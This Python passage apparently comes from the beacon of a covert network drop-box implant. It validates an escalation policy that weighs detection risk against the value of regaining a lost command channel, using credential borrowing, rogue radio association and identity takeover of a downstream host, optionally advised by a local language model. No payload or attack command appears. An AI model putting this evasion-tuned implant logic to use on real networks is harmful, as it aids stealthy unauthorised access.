_WAY_OUT_RADIO_ROUTE_VERSION = 2
# How many starts may try to put that route back before the record is
# dropped. A record that cannot come true costs the trail a `rolled:
# false` line at every start, for ever, about a rung that rolled back
# cleanly -- and the trail is what an operator reads to decide whether
# the box is clean.
_WAY_OUT_RADIO_ROUTE_TRIES = 3
# Every route type `ip route show` prints *before* the destination, which
# is all of them bar the unicast default: a reader testing the first word
# for `default` sees none of these, and they are in the same key as this
# rung's own route -- so each is a route the install can collide with and
# each is a route the replay has to be able to put back. Measured, with
# one of these in table 100 and `ip route add default via X dev Y table
# 100` beside it:
#
#   local        File exists, and `replace` *destroys* it
#   blackhole    File exists, and `replace` destroys it
#   unreachable  File exists, and `replace` destroys it
#   prohibit     File exists, and `replace` destroys it
#   throw        File exists, and `replace` destroys it
#   broadcast    `Nexthop has invalid gateway` -- the install fails
#   anycast      `Nexthop has invalid gateway` -- the install fails
#   multicast    `Nexthop has invalid gateway` -- the install fails
#
# So three of them stop this rung instead of being destroyed by it, and
# all eight are put back by `ip route replace <type> default ...`. The
# list is the whole set rather than the five that are destructive,
# because the question this reader answers is "what is in my key", and
# the install's own failure path is what handles the other three.
#
# `local default dev lo` is the one that matters most: it is the
# canonical TPROXY recipe, and `ip route add local default dev lo table
# 100` is in every transparent-proxy guide there is. A fail-closed
# `blackhole default` is the second.
_RADIO_ROUTE_TYPES = ("local", "broadcast", "anycast", "multicast",
                      "blackhole", "unreachable", "prohibit", "throw")
# This rung's own `dhclient` pid file. Both of this project's DHCP
# clients used dhclient's default -- `/var/run/dhclient.pid` -- and
# `dhclient -r` ends whatever that file names, so rung 4's teardown
# released *this* client and left its own renewing a lease taken under
# the downstream host's identity. Under the state directory with the
# lease, which is mode 0700 and the one place this design puts files.
# **Not under the state directory**, which is `/opt/raccoon/state` and
# survives a reboot. `dhclient -r` sends a signal to whatever pid the
# file names, with no check of any kind -- measured -- and this rung
# reads it at the *start* of every attempt now. An end of the beacon
# that skips the rollback leaves the file naming a pid: SIGKILL after
# `TimeoutStopSec`, an OOM kill, or a power cut on a drop box. After the
# next boot that number belongs to something else. `/run` is tmpfs on
# the images this ships on, which is the same reason `nac_bypass` keeps
# its own there.
_WAY_OUT_RADIO_PID = "/run/raccoon-radio.pid"
# Where the kernel says what an interface is doing. A constant because
# the rung's rollback has to tell a step it took from a state it found,
# and a test cannot write under `/sys`.
# The same directory as `_SYSFS_NET`, 2,400 lines up, and deliberately
# a second name: that one is the interface *list* this rung reads to
# find a radio, this one is the per-device files it reads for state. A
# test or a container rig that redirects one and not the other gets a
# reader looking at the real kernel, which is worth knowing when a
# fixture answers something impossible.
_RADIO_SYSFS = _SYSFS_NET
_WAY_OUT_STATE_VERSION = 1
_WAY_OUT_DOCUMENT_VERSION = 1
_WAY_OUT_BORROW_VERSION = 1

# The two flags the *tap* can set, and only these two are absorbed from a
# document. `proxy_found` and `dns_answered` are findings of a leg -- a
# proxy that refused this implant, a resolver that answered it -- so taking
# either from the scout would let it claim something no leg had tried.
_WAY_OUT_TAP_FLAGS = {
    "dot1x_seen": _RESCUE_FLAG_DOT1X_SEEN,
    "portal_answered": _RESCUE_FLAG_PORTAL_ANSWERED,
}

# ── The rungs' prices, copied from software/agent/safety.py's WAY_OUT_TABLE ──
#
# `(points, p_success, p_detect)` per row, and a copy for the reason the
# rescue record is one: this file is served to a target as source text, so
# `from software.agent import safety` would not resolve there.
# `test_way_out_gate.py` compares the two and fails when they drift.
#
# Not in `gate.Gate` either, and not only because of the import: that class
# needs a SQLite connection, a `run_id`, an approvals table and an event
# loop (`gate.py:258-307`), none of which exists on an implant with no
# channel. What is reproduced here is the inequality and nothing else.
_WAY_OUT_ROWS = {
    "way_out_borrow": (20, 0.5, 0.35),
    "way_out_radio": (20, 0.4, 0.5),
    "way_out_identity": (20, 0.5, 0.8),
}

# Which row prices which rung. Rung 1 is evidence only, so it has no row:
# three rows, four rungs.
_WAY_OUT_ROW_OF = {
    2: "way_out_borrow",
    3: "way_out_radio",
    4: "way_out_identity",
}

# Every verb's rung. A verb with no entry here could not be priced, so it
# would reach the implant's own decision ungated -- which is the hole the
# first draft of this design left and the reason both the policy path and
# the model path go through `_way_out_allows`.
_WAY_OUT_RUNG_OF = {
    "proxy": 2,
    "rediscover": 2,
    "gsocket": 2,
    "credential": 2,
    "portal": 2,
    "radio": 3,
    "identity": 4,
}

# The rungs the three verbs this file has always had live on. With
# `c2.way_out` off, those verbs behave exactly as they do today -- no
# arithmetic, no new refusal -- and anything above this rung is refused
# with a reason. That is the distribution rule: the ladder arrives with
# the scout, and a build without one keeps today's behaviour.
_WAY_OUT_UNGATED_RUNG = 2

# A model's probability estimate is advisory. The span is
# `safety.clamp_llm_adjustment`'s, copied with the floor and ceiling that
# keep a clamped value a probability.
_WAY_OUT_CLAMP_SPAN = 0.2
_WAY_OUT_P_MIN = 0.01
_WAY_OUT_P_MAX = 0.99

_WAY_OUT_BLOCK_KEYS = ("enabled", "state_dir", "document_max_age_seconds",
                       "points_per_hour", "points_max", "risk_coefficient",
                       "ev_threshold", "dot1x_detect", "portal_detect",
                       "model")
_WAY_OUT_MODEL_KEYS = ("enabled", "endpoint", "name", "timeout_seconds")

# The defaults, and where each number comes from.
#
# `document_max_age_seconds` is the fresh-or-ignore window: a document
# older than this is ignored, so a dead scout degrades to the five lines
# of evidence the decider already had rather than to a stale decision.
# 900 is three times the shipped beacon interval's publishing cadence, so
# a scout that missed one publish is still believed and one that died is
# not.
#
# `points_per_hour` and `points_max` are the curve. `points` is the value
# of what the action unlocks (`safety.py:420-428`), and the value of a
# restored channel is not constant: a channel back in the first hour is
# worth a check-in, and one back after a week is the difference between an
# operation and a dead device in a rack. That curve is the whole mechanism
# behind the human's stated appetite -- dark is useless -- expressed as a
# number rather than as a rule that fires.
#
# `risk_coefficient` and `ev_threshold` are the shipped agent profile's
# (`config.py:652-659`), copied rather than imported: a drop-box has no
# campaign configuration and no `RISK_PROFILES`.
#
# `dot1x_detect` and `portal_detect` are the two evidence modifiers. A
# port that authenticates is a port somebody configured and therefore
# watches, so `dot1x_seen` raises the identity rung's detection
# probability; a network that redirects every browser sees credential
# prompts answered all day, so `portal_answered` lowers the borrow rung's.
_WAY_OUT_DEFAULTS = {
    "state_dir": "",
    "document_max_age_seconds": 900,
    "points_per_hour": 5,
    "points_max": 100,
    "risk_coefficient": 33,
    "ev_threshold": 0,
    "dot1x_detect": 0.15,
    "portal_detect": -0.10,
}
# `scout/scout.py`'s `_CAPTURE_SLICE`, **copied** -- `beacon.py` is
# served to a target as source text and may import nothing from this
# repository, the same reason `_RESCUE_CLASSES` and `_WAY_OUT_ROWS` are
# copies. A comparison test in `test_way_out_handoff` holds the two
# together. It is read here to bound `model.timeout_seconds`: the
# scout's cycle spends this many seconds capturing before it asks.
_WAY_OUT_CAPTURE_SLICE = 15

# The smallest deadline an **enabled** model can be given and still be
# expected to answer. Measured, not chosen: a real `qwen2.5:0.5b` in an
# arm64 container with this design's own CPU and memory limits answered
# in **0.49 s to 3.34 s** over twelve asks, which the design's
# `## Measurements` records. Ten seconds is three times that worst case
# -- headroom for a larger model or a busier device, and still far
# enough below the shipped 120 to leave the ordinary case untouched.
_WAY_OUT_MODEL_FLOOR = 10

_WAY_OUT_MODEL_DEFAULTS = {
    "enabled": False,
    # Loopback, and the reader refuses anything else by name. The model
    # exists for this implant's own decision; a listener reachable from the
    # target segment would hand it to anyone on the network the implant is
    # hiding in.
    "endpoint": "http://127.0.0.1:11434",
    "name": "",
    # The agent's own page allows a local link 300 seconds against 120 for
    # a hosted one and says how much of that a Pi uses "has not been
    # measured for this page" (`docs/AGENT.md:491-493`). 120 here, because
    # nothing waits on it: the beacon reads a file.
    "timeout_seconds": 120,
}

# The whole-number settings, each with the smallest value that still means
# something. `ev_threshold` is not here: zero is the shipped threshold and
# a negative one is a legitimate "allow a little below break-even".
# The whole-number settings, each with the smallest value that still
# leaves the feature meaning something. `ev_threshold` is separate below.
#
# These were 1, 0, 1 and 1, and every one of those is legal and breaks the
# feature in a way nothing says out loud. `points_per_hour: 0` is the
# natural way to write "no time-based escalation" and it closes the gate
# for ever -- including for the three verbs that worked before the way out
# existed. `points_max: 1` and `risk_coefficient: 1` do the opposite:
# a small coefficient opens the irreversible rung on the first cycle the
# decider may act. And `document_max_age_seconds: 1` leaves every document
# stale before it is read, so the rungs that need one are dead while the
# scout captures nearly continuously.
#
# **A floor per setting is not the promise, though**, and a review proved
# it: 10 is the smallest coefficient accepted here and it puts all three
# rungs at hour 0, because rung 4 needs `20 * 0.5 - c * 0.8 <= 0` and so
# a floor of 13 -- and rung 3 needs 17. These floors catch a mistake with
# a reason that names the setting; the promise itself is checked against
# the table in `_way_out_keeps_a_ladder`.
_WAY_OUT_WHOLE = {
    # Two capture slices, so a document can be written before it expires.
    "document_max_age_seconds": 30,
    "points_per_hour": 1,
    # Above the rows' own `points`, or the curve cannot move at all.
    # **Not** the number that keeps the ladder reachable, which depends
    # on the coefficient and the threshold as well:
    # `_way_out_keeps_it_reachable` computes that and refuses with the
    # arithmetic in the message. This floor catches 0 to 20, where the
    # curve cannot move past the rows' own points at all.
    "points_max": 21,
    "risk_coefficient": 10,
}
# The two probability modifiers, which are fractions and may be negative.
_WAY_OUT_FRACTIONS = ("dot1x_detect", "portal_detect")


def _way_out_disabled() -> dict:
    """The shape a refusal returns: off, with nothing to read or write.

    `state_dir` is emptied as well as `enabled` cleared, for the reason
    `_egress_disabled` zeroes the budget: a refused block that kept the
    operator's directory would leave a later reader which forgot to check
    `enabled` with a path to write an artefact to.
    """
    block = dict(_WAY_OUT_DEFAULTS)
    block["enabled"] = False
    block["state_dir"] = ""
    block["model"] = dict(_WAY_OUT_MODEL_DEFAULTS)
    return block


def read_way_out_policy(block) -> dict:
    """Read `c2.way_out`, or say once why it cannot be used.

    Never raises, for the reason `read_egress_policy` gives in full: there
    is nothing below the beacon to catch a block that stopped it, so a
    refusal here would have cost the access in order to protect a setting.
    A block that is absent, incomplete or unusable reads as **off, with the
    reason logged once**.

    Validated whether it is enabled or not, and the shipped one is
    disabled: a trap in a disabled block is a trap waiting for the day
    somebody enables it.
    """
    if block is None:
        return _way_out_disabled()
    try:
        return _way_out_policy(block)
    except ValueError as exc:
        logger.warning("The way out is off: %s", exc)
        return _way_out_disabled()
    except Exception as exc:
        # **And anything else this reading can do**, because the promise
        # above is the whole of why this function exists: a round found
        # `ev_threshold: .inf` reaching `_way_out_least_points`, where
        # `int(math.floor(inf))` raises `OverflowError` -- out of here,
        # out of `main.py`'s one-second poller and out of the scout's
        # `main()`, each under its own comment saying this cannot raise.
        # The value is refused by its own reader now; this is the net
        # under the next arithmetic somebody adds to a rule.
        logger.warning(
            "The way out is off: reading c2.way_out raised %s: %s",
            type(exc).__name__, exc)
        return _way_out_disabled()


def _way_out_policy(block) -> dict:
    """`read_way_out_policy`'s reading, raising on anything bad."""
    if not isinstance(block, dict):
        raise ValueError(
            "c2.way_out is %r, which is not a mapping of %s"
            % (block, ", ".join(_WAY_OUT_BLOCK_KEYS)))
    unknown = [key for key in block if key not in _WAY_OUT_BLOCK_KEYS]
    if unknown:
        raise ValueError(
            "c2.way_out has %s, which is not a setting it has: it takes %s"
            % (", ".join(repr(key) for key in unknown),
               ", ".join(_WAY_OUT_BLOCK_KEYS)))

    # Read by value and never as `bool(...)`: `bool("false")` is True and
    # YAML does not unquote a quoted scalar, so `enabled: "false"` would
    # switch on a second capture reader and a cross-process trigger out of
    # a file that says the opposite.
    raw_enabled = block.get("enabled", False)
    if not isinstance(raw_enabled, bool):
        raise ValueError(
            "c2.way_out.enabled is %r, and only the boolean true enables it "
            "-- an unquoted true or false is what this setting takes"
            % (raw_enabled,))

    policy = dict(_WAY_OUT_DEFAULTS)
    policy["enabled"] = raw_enabled
    policy["state_dir"] = _way_out_state_dir(block.get("state_dir"),
                                             raw_enabled)
    for key, floor in _WAY_OUT_WHOLE.items():
        policy[key] = _way_out_whole(key, block.get(key, policy[key]), floor)
    policy["ev_threshold"] = _way_out_threshold(
        block.get("ev_threshold", policy["ev_threshold"]),
        policy["points_max"])
    for key in _WAY_OUT_FRACTIONS:
        policy[key] = _way_out_fraction(key, block.get(key, policy[key]))
    policy["model"] = _way_out_model(
        block.get("model"), policy["document_max_age_seconds"])
    _way_out_keeps_a_ladder(policy)
    return policy


def _way_out_keeps_a_ladder(policy: dict) -> None:
    """Refuse a configuration under which a loud rung starts available.

    **The floors were not the claim.** Three comments here and a bold
    sentence on `docs/WAY_OUT.md` say an operator cannot buy a loud
    rescue with a number in a file -- and the smallest
    `risk_coefficient` the floor accepts, 10, puts *all three* rungs at
    hour 0: rung 4 needs `20 * 0.5 - c * 0.8 <= 0`, so the floor would
    have had to be 13. `ev_threshold`'s bound was wrong by its whole
    range: anything under about -16.4 opens rung 4 immediately and the
    reader took -100. The ordering rule added later was satisfied and
    irrelevant, because rungs that all cross at hour 0 cross in order.

    So the claim is checked instead of approximated. Each number keeps
    its own floor -- they catch a mistake with a reason naming the
    setting -- and this is the property they were standing in for: at
    the base points, with no time dark and no evidence, the two loud
    rungs must not be allowed. The quiet rung may be; `portal_answered`
    bringing it to hour 0 is a documented, intended crossing.

    Computed from `_WAY_OUT_ROWS`, so it cannot drift when the table
    moves, and from the *prior* detection probabilities: `dot1x_detect`
    may only raise rung 4's and `portal_detect` only lower rung 2's, both
    checked elsewhere, so the priors are the loud rungs' easiest case.

    **And from the model's ceiling when the model is on.** `p_success`
    is the one term a model may move, by `_WAY_OUT_CLAMP_SPAN`, and this
    checked the prior alone -- so with `model.enabled` there were
    accepted coefficients (16 to 24) and accepted thresholds (-8 to -5,
    one line inside the documented meaning of that setting) under which
    a model's estimate opened **rung 3** on the first cycle the decider
    may act: an IP-phone-shaped device associating with a guest SSID with
    no time dark at all, which is the "rescue that starts loud" this
    design names as an anti-goal. Rung 4 was already safe, because
    `_way_out_out_of_order` makes it wait for rung 3's prior and this
    check requires that prior to be shut -- but "the loudest rung is
    safe" was not the claim.
    """
    coefficient = float(policy["risk_coefficient"])
    threshold = float(policy["ev_threshold"])
    # The `min` below is unobservable with these rows -- every prior plus
    # the span is at most 0.7 -- and is recorded here rather than
    # engineered away, like `_way_out_out_of_order`'s own survivor: it is
    # there because a clamped value has to stay a probability, which is a
    # property of the clamp and not of today's table.
    reach = (_WAY_OUT_CLAMP_SPAN
             if (policy.get("model") or {}).get("enabled") else 0.0)
    for rung in sorted(_WAY_OUT_ROW_OF):
        if rung <= _WAY_OUT_UNGATED_RUNG:
            continue
        row = _WAY_OUT_ROW_OF[rung]
        points, prior, detect = _WAY_OUT_ROWS[row]
        success = min(_WAY_OUT_P_MAX, prior + reach)
        if points * success - coefficient * detect > threshold:
            raise ValueError(
                "c2.way_out's numbers put rung %d (%s) past the gate with "
                "no time dark at all -- %d points * %.2f - %.0f * %.2f = "
                "%.1f, which exceeds ev_threshold %.1f -- so the loudest "
                "moves would be available on the first cycle the decider "
                "may act. The ladder needs elapsed time *and* repeated "
                "failure: raise risk_coefficient (at least %d with these "
                "rows%s) or raise ev_threshold"
                % (rung, row, points, success, coefficient, detect,
                   points * success - coefficient * detect, threshold,
                   _way_out_least_coefficient(threshold, reach),
                   ", and this model's estimate" if reach else ""))
    # Reachability first, because "nothing crosses" and "they all cross
    # together" are both true of a policy that opens nothing, and the
    # sibling rule names the setting an operator has to change.
    _way_out_keeps_it_reachable(policy)
    _way_out_keeps_the_rungs_apart(policy, reach)


def _way_out_keeps_the_rungs_apart(policy: dict, reach: float) -> None:
    """Refuse a configuration that collapses the ladder into one hour.

    **The check above asks about hour 0 only**, and the curve is what
    carries a rung from refused to allowed: `points_per_hour` has a
    floor, for the mistake that closes the gate for ever, and no
    ceiling at all. So `points_per_hour: 33` -- a number an operator
    writing "a channel back after a day is worth a great deal" reaches
    easily, with the rows' own points at 20 -- was accepted and put
    **rung 4 in the first hour dark**, six hours before this feature's
    own page says it can be reached, with no warning at read time.
    Measured by walking the gate over the cycle count:

        points_per_hour: 5   (shipped)  credential 1 h, radio 5 h, identity 7 h
        points_per_hour: 13             credential 1 h, radio 2 h, identity 3 h
        points_per_hour: 20             credential 1 h, radio 2 h, identity 2 h
        points_per_hour: 33             credential 1 h, radio 1 h, identity 1 h

    The reader refused every mistake that costs availability and
    accepted the one that spends the port -- which is the wrong way
    round for a rung the page calls irreversible, and the same shape
    `_way_out_keeps_it_reachable` was written for in the other
    direction.

    So the property is stated: each priced rung that the curve reaches
    at all must cross **strictly later** than the one below it. That is
    what "the ladder" means, it is what the page's crossing table says,
    and it is computed from `_WAY_OUT_ROWS` so it cannot drift when the
    table moves.

    "That the curve reaches at all" is the one exception, and it is
    `_way_out_keeps_it_reachable`'s finding rather than this one's: two
    rungs a ceiling puts out of reach together are not a collapsed
    ladder, and the rule that names the setting to change for them is
    the other one. A *quieter* rung out of reach while a louder one is
    not is still caught here, because then only one of the two is
    `inf`. The summary above claimed the property unconditionally while
    the loop below had always had the exception.
    """
    crossings = []
    for rung in sorted(_WAY_OUT_ROW_OF):
        if rung <= _WAY_OUT_UNGATED_RUNG:
            continue
        row = _WAY_OUT_ROW_OF[rung]
        _points, prior, detect = _WAY_OUT_ROWS[row]
        success = min(_WAY_OUT_P_MAX, prior + reach)
        crossings.append((rung, row,
                          _way_out_hours_for(policy, success, detect)))
    for (below, lower, early), (rung, row, late) in zip(crossings,
                                                        crossings[1:]):
        # A rung the curve never reaches is not a collapse: that is the
        # reachability rule's finding, and it names the setting to
        # change. A quieter rung that never opens while a louder one
        # does is caught here, because `early` is then `inf` and `late`
        # is not.
        if early == float("inf") and late == float("inf"):
            continue
        if late <= early:
            raise ValueError(
                "c2.way_out's numbers collapse the ladder: rung %d (%s) "
                "opens after %g hour(s) dark and rung %d (%s) after %g, so "
                "the louder move is available no later than the quieter "
                "one. points_per_hour %g is what carries a rung from "
                "refused to allowed, and it has a floor rather than a "
                "ceiling -- lower it, or raise risk_coefficient, so that "
                "each rung opens strictly after the one below it"
                % (below, lower, early, rung, row, late,
                   float(policy["points_per_hour"])))


def _way_out_hours_for(policy: dict, success: float,
                       detect: float) -> float:
    """Whole hours dark before a rung with these priors crosses.

    The inverse of `_way_out_points` for one row, as a closed form for
    the reason `_way_out_least_coefficient` is one: this runs on the
    startup path of three processes and must not be able to hang
    instead of printing its refusal -- and `points_max` has no upper
    bound, so a loop over the curve is not bounded by anything an
    operator cannot write.

    The gate's own comparison is strict (`>`), so a rung whose points
    exactly equal what it needs has **not** crossed, and this answers
    the first whole hour that does. `inf` for a ceiling the curve never
    reaches, which `_way_out_keeps_it_reachable` refuses by its own
    rule.
    """
    # The same expression `_way_out_points` starts its curve from --
    # the quietest priced rung's own points -- rather than a second
    # constant that could drift from it.
    base = float(_WAY_OUT_ROWS[_WAY_OUT_ROW_OF[
        min(_WAY_OUT_ROW_OF)]][0])
    per_hour = float(policy["points_per_hour"])
    ceiling = float(policy["points_max"])
    need = (float(policy["risk_coefficient"]) * detect
            + float(policy["ev_threshold"])) / success
    if base > need:
        return 0.0
    if ceiling <= need:
        return float("inf")
    return float(math.floor((need - base) / per_hour) + 1)


def _way_out_keeps_it_reachable(policy: dict) -> None:
    """Refuse a configuration under which no rung can ever open.

    The mirror of the rule above, and it was missing: that one asks
    whether a loud rung starts available and **nothing** asked whether
    any rung can be reached at all. `points_max` caps the curve, and the
    floor it was given -- 21 -- was computed against the rows' own
    `points` (20) instead of against the quietest rung's crossing: rung
    2 needs `points * 0.5 > 33 * 0.35`, which is 23.1 with the shipped
    coefficient and threshold. So `points_max: 21`, the lowest number
    this reader accepts, closed the gate for ever -- and with
    `c2.way_out` on, *every* verb of the decider is priced, including the
    ones that worked before this feature existed. That is the exact harm
    the comment on `points_per_hour`'s floor describes, through its
    sibling setting. `risk_coefficient` and `ev_threshold` have no upper
    bound and do the same from the other side.

    At `points_max`, with no evidence modifier, the **quietest priced
    rung** must cross. That is the weakest statement that keeps the
    ladder a ladder, and deliberately not "every rung must cross": a
    configuration under which the radio and the identity stay out of
    reach for ever is one an operator may mean, and refusing it would
    turn a cautious choice into a feature switched on and silently off.
    A configuration where *nothing* can ever cross is the one nobody
    means.
    """
    coefficient = float(policy["risk_coefficient"])
    threshold = float(policy["ev_threshold"])
    points = float(policy["points_max"])
    rung = min(_WAY_OUT_ROW_OF)
    row = _WAY_OUT_ROW_OF[rung]
    _points, prior, detect = _WAY_OUT_ROWS[row]
    if points * prior - coefficient * detect <= threshold:
        raise ValueError(
            "c2.way_out's numbers never let rung %d (%s) past the gate: at "
            "its own ceiling of %g points, %g * %.2f - %.0f * %.2f = %.1f, "
            "which does not exceed ev_threshold %.1f. However long this "
            "implant stays dark the decider would decline every cycle -- "
            "including the verbs that worked before the way out existed. "
            "Raise points_max (at least %d with these rows), or lower "
            "risk_coefficient or ev_threshold"
            % (rung, row, points, points, prior, coefficient, detect,
               points * prior - coefficient * detect, threshold,
               _way_out_least_points(coefficient, threshold)))


def _way_out_least_points(coefficient: float, threshold: float) -> int:
    """The smallest whole `points_max` that leaves the quietest rung open.

    A closed form for the same reason `_way_out_least_coefficient` is
    one: this runs on the startup path of three processes and must not
    be able to hang instead of printing its refusal.
    """
    _points, prior, detect = _WAY_OUT_ROWS[_WAY_OUT_ROW_OF[
        min(_WAY_OUT_ROW_OF)]]
    need = (coefficient * detect + threshold) / prior
    # The `max` is unreachable through the rule -- it only fires when the
    # operator's own ceiling already failed the inequality, which forces
    # `need` above that ceiling -- and is kept because this is a reader
    # anything may call: a suggestion has to be a number an operator can
    # write, whatever it is handed.
    return max(1, int(math.floor(need)) + 1)


def _way_out_least_coefficient(threshold: float, reach: float = 0.0) -> int:
    """The smallest whole coefficient that keeps both loud rungs shut.

    A closed form and not a loop: `need` is derived from the operator's
    own `points_max` and `ev_threshold`, neither of which has an upper
    bound, so counting up by one took ten seconds at
    `points_max: 200000000` and is linear from there -- on the startup
    path of three processes, inside a reader whose whole stance is "log
    a reason, hand back a disabled block, never cost a process its
    loop". It must not be able to hang instead of printing its refusal.
    """
    least = 1
    for rung, row in sorted(_WAY_OUT_ROW_OF.items()):
        if rung <= _WAY_OUT_UNGATED_RUNG:
            continue
        points, prior, detect = _WAY_OUT_ROWS[row]
        success = min(_WAY_OUT_P_MAX, prior + reach)
        need = (points * success - threshold) / detect
        # Strictly greater, so the number suggested is one the rule
        # itself accepts: at a coefficient exactly equal to `need` the
        # rung is already shut (the gate's comparison is strict), so this
        # is one more conservative than it has to be -- deliberately, in
        # advice an operator is going to paste into a file.
        least = max(least, int(math.floor(need)) + 1)
    return least


def _implant_identity_path(raw) -> str:
    """Where this implant keeps its own identity, or "" for none.

    The operator's half of the implant-id finding, and what they decide is
    **where**, because naming the place is naming the cost: an identity
    that survives a restart is a file on a host, which is a forensic
    artifact a build that is a single pasted file does not otherwise
    leave. Empty -- the default, and what `configs/raccoon.yaml` ships --
    means the derived id and nothing on disk.

    Refused rather than defaulted, and the two refusals are the two ways
    to get it silently wrong:

    * **Under `/tmp`.** `raccoon-beacon.service` and
      `raccoon-implant.service` both set `PrivateTmp=true`, so each
      process gets its own `/tmp` and the file would be invisible to the
      other unit and gone on the next boot. The symptom is not an error:
      it is a new agent appearing in the fleet every restart, which reads
      as a redeployed device. `_way_out_state_dir` refuses the same place
      for the same reason.
    * **Relative.** The working directory of a unit is whatever systemd
      gave it, so a relative path names a different file depending on who
      started the beacon.
    """
    if raw is None or raw == "":
        return ""
    if not isinstance(raw, str) or not raw.strip():
        raise ValueError(
            "c2.implant_identity_file is %r. Leave it out for the derived "
            "id and nothing on disk, or name an absolute path where this "
            "implant may keep an identity that survives a restart"
            % (raw,))
    path = raw.strip()
    if path == "/tmp" or path.startswith("/tmp/"):
        raise ValueError(
            "c2.implant_identity_file is %r, which is under /tmp: "
            "raccoon-beacon.service and raccoon-implant.service both set "
            "PrivateTmp=true, so each process would get its own private "
            "/tmp -- the identity would be invisible to the other unit and "
            "gone on the next boot, and the fleet would gain a new agent "
            "every restart" % (raw,))
    if not path.startswith("/"):
        raise ValueError(
            "c2.implant_identity_file is %r, which is not absolute. A "
            "unit's working directory is whatever systemd gave it, so a "
            "relative path names a different file depending on who started "
            "the beacon" % (raw,))
    return path


def _way_out_state_dir(raw, enabled: bool) -> str:
    """Where the two files live, which may not be under `/tmp`.

    Refused rather than defaulted, because the symptom of getting it wrong
    is silence: `raccoon-beacon.service` and `raccoon-implant.service` both
    set `PrivateTmp=true`, so each process gets its own private `/tmp` and
    the handoff would simply never happen -- on the one host nobody can
    debug remotely.
    """
    if raw is None and not enabled:
        return ""
    if not isinstance(raw, str) or not raw.strip():
        raise ValueError(
            "c2.way_out.state_dir is %r, and the beacon and the scout meet "
            "over files in it, so it has to name a directory. It may not be "
            "under /tmp: both units set PrivateTmp=true, so each process "
            "would get its own and the handoff would silently never happen"
            % (raw,))
    path = raw.strip()
    if path == "/tmp" or path.startswith("/tmp/"):
        raise ValueError(
            "c2.way_out.state_dir is %r, which is under /tmp: both "
            "raccoon-beacon.service and raccoon-implant.service set "
            "PrivateTmp=true, so each process would get its own private /tmp "
            "and the beacon and the scout would never see each other's files"
            % (raw,))
    return path


def _way_out_whole(key: str, raw, floor: int) -> int:
    # `isinstance(True, int)` is True in Python, so a stray YAML boolean
    # would otherwise read as one.
    if isinstance(raw, bool) or not isinstance(raw, int):
        raise ValueError("c2.way_out.%s is %r, which is not a whole number"
                         % (key, raw))
    if raw < floor:
        raise ValueError(
            "c2.way_out.%s is %r, and anything below %d would leave this "
            "feature on with nothing it could ever do: say enabled: false if "
            "that is what is meant" % (key, raw, floor))
    return raw


def _way_out_threshold(raw, points_max):
    """The EV threshold, bounded below so it is still a threshold.

    The bound is the curve's own ceiling: a threshold below `-points_max`
    cannot be crossed *back* by any evidence, so it is not a threshold at
    all.

    It is **not** the bound that keeps the loud rungs shut, and the
    sentence here used to claim it was: a review measured -17, well
    inside this bound, opening every rung at hour 0. That promise is
    checked against the table in `_way_out_keeps_a_ladder`, which is
    reached with this value already read.
    """
    if isinstance(raw, bool) or not isinstance(raw, (int, float)):
        raise ValueError("c2.way_out.ev_threshold is %r, which is not a "
                         "number" % (raw,))
    # **And not every float is a number the gate can compare against.**
    # `yaml` resolves `.nan` and `.inf`, and this is the one operator-
    # written float that reaches the arithmetic: `NaN` makes every
    # comparison False, so the decider declines every cycle for ever --
    # exactly what `_way_out_keeps_it_reachable` exists to refuse, and
    # invisible to it, because its own test is a comparison. `inf`
    # reaches `_way_out_least_points`, where `int(math.floor(inf))`
    # raises `OverflowError` out of a reader three processes call under
    # docstrings that say it never raises. The three siblings of this
    # value -- `_clamp_interval`, `_way_out_clamp`, `_way_out_stamp` --
    # each guard non-finite numbers; this one did not.
    try:
        number = float(raw)
    except (TypeError, ValueError, OverflowError):
        raise ValueError("c2.way_out.ev_threshold is %r, which is not a "
                         "number this gate can hold" % (raw,))
    if number != number or number in (float("inf"), float("-inf")):
        raise ValueError(
            "c2.way_out.ev_threshold is %r, and %s, so the decider would "
            "decline every cycle however long this implant stayed dark -- "
            "including the verbs that worked before the way out existed"
            % (raw,
               "every comparison against NaN is false" if number != number
               else "nothing the curve can reach is above an infinite "
                    "threshold"))
    if raw < -points_max:
        raise ValueError(
            "c2.way_out.ev_threshold is %r, and anything below -%d is below "
            "what the curve can ever reach, so it is not a threshold: no "
            "evidence and no amount of time dark could cross back over it"
            % (raw, points_max))
    return raw


# Which way each modifier is allowed to point, and the sentence that says
# why. The range alone was not enough: `dot1x_detect: -0.4` is a legal
# fraction and it put the irreversible rung two hours *ahead* of the
# reversible one -- an inversion the operator's page promises in bold is
# impossible. The page's own wording invites the mistake, too, since it
# says the modifier "raises" a probability and an operator thinking in
# "less detectable" writes a negative.
_WAY_OUT_DIRECTIONS = {
    "dot1x_detect": (
        1, "raises the identity rung's detection probability, because a "
           "port that authenticates is a port somebody configured and "
           "therefore watches, so it is zero or more"),
    "portal_detect": (
        -1, "lowers the borrow rung's detection probability, because a "
            "network that redirects every browser sees credential prompts "
            "answered all day, so it is zero or less"),
}


def _way_out_fraction(key: str, raw) -> float:
    if isinstance(raw, bool) or not isinstance(raw, (int, float)):
        raise ValueError("c2.way_out.%s is %r, which is not a number"
                         % (key, raw))
    value = float(raw)
    if not -1.0 < value < 1.0:
        raise ValueError(
            "c2.way_out.%s is %r, and it moves a probability, so it is a "
            "fraction strictly between -1 and 1" % (key, raw))
    sign, reason = _WAY_OUT_DIRECTIONS[key]
    if value * sign < 0:
        raise ValueError(
            "c2.way_out.%s is %r, and it %s. A modifier pointing the other "
            "way inverts the ladder, which is the one thing a policy may "
            "not do" % (key, raw, reason))
    return value


def _way_out_model(raw, document_max_age: int) -> dict:
    """The scout's model client. Read here so a typo is refused once.

    `document_max_age` is passed in because the model's deadline has to
    be bounded by it: the scout asks on its **publishing thread**, and
    it publishes every `document_max_age_seconds / 2` (`scout/scout.py`'s
    `main`, not `__main__.py`, which an earlier version of this
    docstring cited and which has eight lines and no such call). A
    `timeout_seconds` above that silently stops the thing the scout
    exists for -- the beacon's document goes stale, the freshness window
    ignores it, and the ladder quietly drops to the five lines of
    evidence the decider already had, with nothing saying why. The
    setting had a floor of 1 and no ceiling at all.
    """
    if raw is None:
        # **Through the same bound as a written block.** This early
        # return handed back the defaults unchecked, so the one
        # construction that carries no `model` mapping at all kept a
        # 120 s deadline on a window that leaves 15 -- the bound
        # enforced on one path and not its sibling, which is this
        # review's commonest species. `_way_out_model(None, ...)` is
        # what a file with no `model:` key produces, which is most
        # files.
        raw = {}
    if not isinstance(raw, dict):
        raise ValueError(
            "c2.way_out.model is %r, which is not a mapping of %s"
            % (raw, ", ".join(_WAY_OUT_MODEL_KEYS)))
